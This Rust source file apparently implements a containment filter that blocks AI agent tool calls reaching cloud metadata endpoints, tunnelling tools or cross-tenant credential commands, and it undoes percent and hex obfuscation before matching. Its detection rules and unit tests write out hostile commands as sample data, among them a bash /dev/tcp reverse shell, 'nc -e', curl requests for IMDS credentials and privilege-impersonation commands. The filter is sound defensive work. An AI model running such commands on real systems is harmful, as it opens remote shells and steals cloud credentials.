use std::sync::OnceLock;

use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::policy::is_shell_tool;

pub const CONTAINMENT_SCAN_LIMIT: usize = 65_536;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize, specta::Type)]
#[serde(rename_all = "kebab-case")]
pub enum ContainmentClass {
    Imds,
    EgressEvasion,
    CrossTenant,
    Unparseable,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ContainmentHit {
    pub class: ContainmentClass,
    pub label: String,
}

impl ContainmentHit {
    pub fn deny_reason(&self, tool_name: &str) -> String {
        format!(
            "Tool \"{tool_name}\" was blocked by the containment rail ({:?}: {}). \
             This rail cannot be lifted in any permission mode.",
            self.class, self.label
        )
    }
}

struct EscapeRule {
    class: ContainmentClass,
    pattern: Regex,
    label: &'static str,
}

const FETCH_NEAR: &str = r"(?:https?://|\bcurl\b|\bwget\b|\binvoke-webrequest\b|\binvoke-restmethod\b|\biwr\b|\birm\b|\bnc\b|\bncat\b|\bsocat\b|/dev/tcp)";

fn near_fetch(target: &str) -> Regex {
    Regex::new(&format!(
        r"(?is)(?:{FETCH_NEAR}).{{0,80}}{target}|{target}.{{0,80}}(?:{FETCH_NEAR})"
    ))
    .unwrap()
}

fn escape_rules() -> &'static [EscapeRule] {
    static RULES: OnceLock<Vec<EscapeRule>> = OnceLock::new();
    RULES.get_or_init(|| {
        vec![
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: near_fetch(r"\b169\.254\.169\.254\b"),
                label: "link-local cloud metadata IPv4 169.254.169.254",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: near_fetch(r"\b169\.254\.170\.2\b"),
                label: "ECS task-credentials IPv4 169.254.170.2",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: near_fetch(r"\b169\.254\.170\.23\b"),
                label: "EKS pod-identity IPv4 169.254.170.23",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: near_fetch(r"\b100\.100\.100\.200\b"),
                label: "Alibaba metadata IPv4 100.100.100.200",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: near_fetch(r"\b192\.0\.0\.192\b"),
                label: "OCI metadata IPv4 192.0.0.192",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: near_fetch(r"\bfd00:ec2::254\b"),
                label: "AWS IMDS IPv6 fd00:ec2::254",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: near_fetch(r"\bmetadata\.google\.internal\b"),
                label: "GCP metadata hostname metadata.google.internal",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: near_fetch(r"\bmetadata\.goog\b"),
                label: "GCP metadata hostname metadata.goog",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/latest/meta-data").unwrap(),
                label: "EC2 IMDS meta-data path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/latest/api/token").unwrap(),
                label: "EC2 IMDSv2 token path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/computeMetadata/v1").unwrap(),
                label: "GCP computeMetadata/v1 path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/metadata/identity/oauth2/token").unwrap(),
                label: "Azure IMDS identity token path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/opc/v2").unwrap(),
                label: "OCI IMDS opc/v2 path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)AWS_CONTAINER_CREDENTIALS_RELATIVE_URI").unwrap(),
                label: "AWS_CONTAINER_CREDENTIALS_RELATIVE_URI",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)AWS_CONTAINER_CREDENTIALS_FULL_URI").unwrap(),
                label: "AWS_CONTAINER_CREDENTIALS_FULL_URI",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(
                    r"\bssh\b(?:\s+-\S+)*\s+-(?:[A-Za-z]*[DLRW])(?:\s|$|=|[0-9A-Za-z.:/])",
                )
                .unwrap(),
                label: "ssh tunnel",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(
                    r"(?is)\bssh\b.*\b(?:LocalForward|RemoteForward|DynamicForward)\b",
                )
                .unwrap(),
                label: "ssh tunnel",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?is)\bssh\b.*ProxyCommand").unwrap(),
                label: "ssh ProxyCommand",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bngrok\b").unwrap(),
                label: "ngrok",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bcloudflared\s+tunnel\b").unwrap(),
                label: "cloudflared tunnel",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bchisel\b").unwrap(),
                label: "chisel",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\biodine\b").unwrap(),
                label: "iodine",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bdnscat").unwrap(),
                label: "dnscat",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bproxychains").unwrap(),
                label: "proxychains",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?is)\b(?:nc|ncat)\b.*\s-e(?:\s|$)").unwrap(),
                label: "nc -e",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?is)\bncat\b.*--(?:exec|sh-exec)\b").unwrap(),
                label: "ncat --exec",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"/dev/tcp/").unwrap(),
                label: "/dev/tcp/",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"/dev/udp/").unwrap(),
                label: "/dev/udp/",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?s)\bcurl\b.*\s-x(?:\s|$|=|\S)").unwrap(),
                label: "curl/wget proxy or resolve flag",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(
                    r"(?is)\b(?:curl|wget)\b.*(?:--socks5\b|--connect-to\b|--resolve\b|--doh-url\b)",
                )
                .unwrap(),
                label: "curl/wget proxy or resolve flag",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\baws\b.*\bsts\b.*\bassume-role\b").unwrap(),
                label: "aws sts assume-role",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?i)assume[-_]role\b").unwrap(),
                label: "assume-role",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?i)--role-arn\b").unwrap(),
                label: "--role-arn",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\bgcloud\b.*impersonate-service-account\b").unwrap(),
                label: "gcloud impersonate-service-account",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(
                    r"(?is)\baz\b.*\baccount\b.*\bget-access-token\b.*--tenant\b",
                )
                .unwrap(),
                label: "az account get-access-token --tenant",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\bkubectl\b.*\bcreate\s+token\b").unwrap(),
                label: "kubectl create token",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\bkubectl\b.*--as(?:=|\s)").unwrap(),
                label: "kubectl --as=",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?i)\bUse-STSRole\b").unwrap(),
                label: "Use-STSRole",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\bGet-AzAccessToken\b.*-TenantId\b").unwrap(),
                label: "Get-AzAccessToken -TenantId",
            },
        ]
    })
}

fn matches_curl_wget_proxy_flag(text: &str) -> bool {
    static CURL_WGET: OnceLock<Regex> = OnceLock::new();
    static PROXY_FLAG: OnceLock<Regex> = OnceLock::new();

    let curl_wget = CURL_WGET.get_or_init(|| Regex::new(r"(?i)\b(?:curl|wget)\b").unwrap());
    let proxy_flag =
        PROXY_FLAG.get_or_init(|| Regex::new(r"(?i)--proxy(?:\s|=(?P<val>\S*)|$)").unwrap());

    let Some(cmd_match) = curl_wget.find(text) else {
        return false;
    };
    let tail = &text[cmd_match.end()..];
    for caps in proxy_flag.captures_iter(tail) {
        let is_off = caps
            .name("val")
            .is_some_and(|m| m.as_str().eq_ignore_ascii_case("off"));
        if !is_off {
            return true;
        }
    }
    false
}

fn hex_nibble(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn decode_once(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut i = 0usize;

    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let (Some(hi), Some(lo)) = (hex_nibble(bytes[i + 1]), hex_nibble(bytes[i + 2])) {
                out.push(char::from((hi << 4) | lo));
                i += 3;
                continue;
            }
        }
        if bytes[i] == b'\\'
            && i + 3 < bytes.len()
            && (bytes[i + 1] == b'x' || bytes[i + 1] == b'X')
        {
            if let (Some(hi), Some(lo)) = (hex_nibble(bytes[i + 2]), hex_nibble(bytes[i + 3])) {
                out.push(char::from((hi << 4) | lo));
                i += 4;
                continue;
            }
        }
        let ch = text[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    out
}

fn decode_all(text: &str) -> String {
    let mut current = text.to_string();
    for _ in 0..3 {
        let next = decode_once(&current);
        if next == current {
            break;
        }
        current = next;
    }
    current
}

pub fn is_mcp_tool_name(tool_name: &str) -> bool {
    let lower = tool_name.trim().to_ascii_lowercase();
    lower == "mcp"
        || lower.starts_with("mcp__")
        || lower.starts_with("mcp:")
        || lower.starts_with("mcp/")
}

pub fn is_web_tool_name(tool_name: &str) -> bool {
    let lower = tool_name.trim().to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "web_fetch"
            | "web_search"
            | "browser_open"
            | "browser_snapshot"
            | "browser_click"
            | "browser_type"
            | "browser_scroll"
            | "browser_screenshot"
            | "browser_close"
    )
}

enum ExtractedPayload {
    Skip,
    Ready { text: String, prefix_http: bool },
    Unparseable(String),
}

fn extract_payload(tool_name: &str, args_json: &Value) -> ExtractedPayload {
    if is_shell_tool(tool_name) {
        let Some(obj) = args_json.as_object() else {
            return ExtractedPayload::Unparseable("unparseable shell arguments".to_string());
        };
        let Some(command) = obj.get("command").and_then(Value::as_str) else {
            return ExtractedPayload::Unparseable(
                "missing or non-string shell command".to_string(),
            );
        };
        if command.len() > CONTAINMENT_SCAN_LIMIT {
            return ExtractedPayload::Unparseable(format!(
                "command exceeds containment scan limit ({} > {CONTAINMENT_SCAN_LIMIT} bytes)",
                command.len()
            ));
        }
        return ExtractedPayload::Ready {
            text: command.to_string(),
            prefix_http: false,
        };
    }

    if is_web_tool_name(tool_name) {
        if !args_json.is_object() {
            return ExtractedPayload::Unparseable("unparseable web tool arguments".to_string());
        }
        let Ok(serialized) = serde_json::to_string(args_json) else {
            return ExtractedPayload::Unparseable("failed to serialize web arguments".to_string());
        };
        if serialized.len() > CONTAINMENT_SCAN_LIMIT {
            return ExtractedPayload::Unparseable(format!(
                "web arguments exceed containment scan limit ({} > {CONTAINMENT_SCAN_LIMIT} bytes)",
                serialized.len()
            ));
        }
        return ExtractedPayload::Ready {
            text: serialized,
            prefix_http: true,
        };
    }

    if is_mcp_tool_name(tool_name) {
        let Some(obj) = args_json.as_object() else {
            return ExtractedPayload::Unparseable("unparseable MCP arguments".to_string());
        };
        if let Some(inner_args) = obj.get("arguments") {
            if !inner_args.is_object() {
                return ExtractedPayload::Unparseable(
                    "MCP arguments field must be a JSON object".to_string(),
                );
            }
        }
        let Ok(serialized) = serde_json::to_string(args_json) else {
            return ExtractedPayload::Unparseable("failed to serialize MCP arguments".to_string());
        };
        if serialized.len() > CONTAINMENT_SCAN_LIMIT {
            return ExtractedPayload::Unparseable(format!(
                "MCP arguments exceed containment scan limit ({} > {CONTAINMENT_SCAN_LIMIT} bytes)",
                serialized.len()
            ));
        }
        let identity = format!("{tool_name} {serialized}");
        return ExtractedPayload::Ready {
            text: identity,
            prefix_http: true,
        };
    }

    ExtractedPayload::Skip
}

pub fn screen_containment(tool_name: &str, args_json: &Value) -> Result<(), ContainmentHit> {
    let (text, prefix_http) = match extract_payload(tool_name, args_json) {
        ExtractedPayload::Skip => return Ok(()),
        ExtractedPayload::Unparseable(detail) => {
            return Err(ContainmentHit {
                class: ContainmentClass::Unparseable,
                label: detail,
            });
        }
        ExtractedPayload::Ready { text, prefix_http } => (text, prefix_http),
    };

    let raw = if prefix_http {
        format!("http:// {text}")
    } else {
        text
    };
    let decoded = decode_all(&raw);

    for rule in escape_rules() {
        if rule.pattern.is_match(&raw) || rule.pattern.is_match(&decoded) {
            return Err(ContainmentHit {
                class: rule.class,
                label: rule.label.to_string(),
            });
        }
    }

    if matches_curl_wget_proxy_flag(&raw) || matches_curl_wget_proxy_flag(&decoded) {
        return Err(ContainmentHit {
            class: ContainmentClass::EgressEvasion,
            label: "curl/wget proxy or resolve flag".to_string(),
        });
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    #[test]
    fn blocks_imds_across_shell_web_and_mcp() {
        let cases = [
            (
                "shell",
                json!({ "command": "curl http://169.254.169.254/latest/meta-data/" }),
            ),
            (
                "shell",
                json!({ "command": "wget http://metadata.google.internal/computeMetadata/v1/" }),
            ),
            (
                "shell",
                json!({ "command": "curl http://[fd00:ec2::254]/latest/api/token" }),
            ),
            (
                "web_fetch",
                json!({ "url": "http://169.254.169.254/metadata/identity/oauth2/token" }),
            ),
            (
                "mcp__http_fetch",
                json!({ "arguments": { "url": "169.254.170.2" } }),
            ),
        ];

        for (tool, args) in cases {
            let err = screen_containment(tool, &args).unwrap_err();
            assert_eq!(err.class, ContainmentClass::Imds, "tool={tool} args={args}");
        }
    }

    #[test]
    fn blocks_egress_evasion_and_allows_benign_curl_post_and_proxy_off() {
        let blocked = [
            "ssh -D 1080 user@bastion",
            "ssh -NL 8080:internal:80 user@bastion",
            "ssh -o ProxyCommand='nc %h %p' host",
            "ngrok http 3000",
            "cloudflared tunnel --url http://localhost:3000",
            "nc 10.0.0.1 4444 -e /bin/sh",
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "curl -x http://proxy:8080 https://example.com",
            "curl --proxy http://proxy:8080 https://example.com",
            "wget --socks5 127.0.0.1:9050 https://example.com",
        ];
        for cmd in blocked {
            let err = screen_containment("shell", &json!({ "command": cmd })).unwrap_err();
            assert_eq!(err.class, ContainmentClass::EgressEvasion, "cmd={cmd}");
        }

        assert!(screen_containment(
            "shell",
            &json!({ "command": "curl -X POST https://api.example.com/health" })
        )
        .is_ok());
        assert!(screen_containment(
            "shell",
            &json!({ "command": "wget --proxy=off https://example.com/file.tar.gz" })
        )
        .is_ok());
    }

    #[test]
    fn blocks_cross_tenant_escalation() {
        let blocked = [
            "aws sts assume-role --role-arn arn:aws:iam::123456789012:role/Admin",
            "gcloud auth print-access-token --impersonate-service-account=admin@proj.iam.gserviceaccount.com",
            "az account get-access-token --tenant 00000000-0000-0000-0000-000000000000",
            "kubectl create token admin -n kube-system",
            "kubectl get secrets --as=system:admin",
            "Use-STSRole -RoleArn arn:aws:iam::123:role/Admin",
            "Get-AzAccessToken -TenantId 11111111-1111-1111-1111-111111111111",
        ];
        for cmd in blocked {
            let err = screen_containment("shell", &json!({ "command": cmd })).unwrap_err();
            assert_eq!(err.class, ContainmentClass::CrossTenant, "cmd={cmd}");
        }
    }

    #[test]
    fn decodes_percent_and_hex_obfuscation_up_to_three_rounds() {
        // Double-encoded "169.254.169.254" (%2531%2536%2539...)
        let encoded = "curl http://%2531%2536%2539.254.169.254/latest/meta-data";
        let err = screen_containment("shell", &json!({ "command": encoded })).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Imds);

        // Hex-escaped "/dev/tcp/"
        let hex_cmd = r"echo hi > \x2fdev\x2ftcp\x2f1.2.3.4/80";
        let err = screen_containment("shell", &json!({ "command": hex_cmd })).unwrap_err();
        assert_eq!(err.class, ContainmentClass::EgressEvasion);
    }

    #[test]
    fn fails_closed_on_oversized_or_malformed_payloads() {
        let oversized = "a".repeat(CONTAINMENT_SCAN_LIMIT + 1);
        let err = screen_containment("shell", &json!({ "command": oversized })).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        let err = screen_containment("shell", &json!({ "cmd": "ls" })).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        let err = screen_containment("shell", &json!("not-an-object")).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        let err = screen_containment("mcp__tool", &json!({ "arguments": ["not-an-object"] }))
            .unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        let err = screen_containment("web_fetch", &json!("https://example.com")).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        // Non-containment FS tools pass cleanly.
        assert!(screen_containment("read_file", &json!({ "path": "README.md" })).is_ok());
    }
}
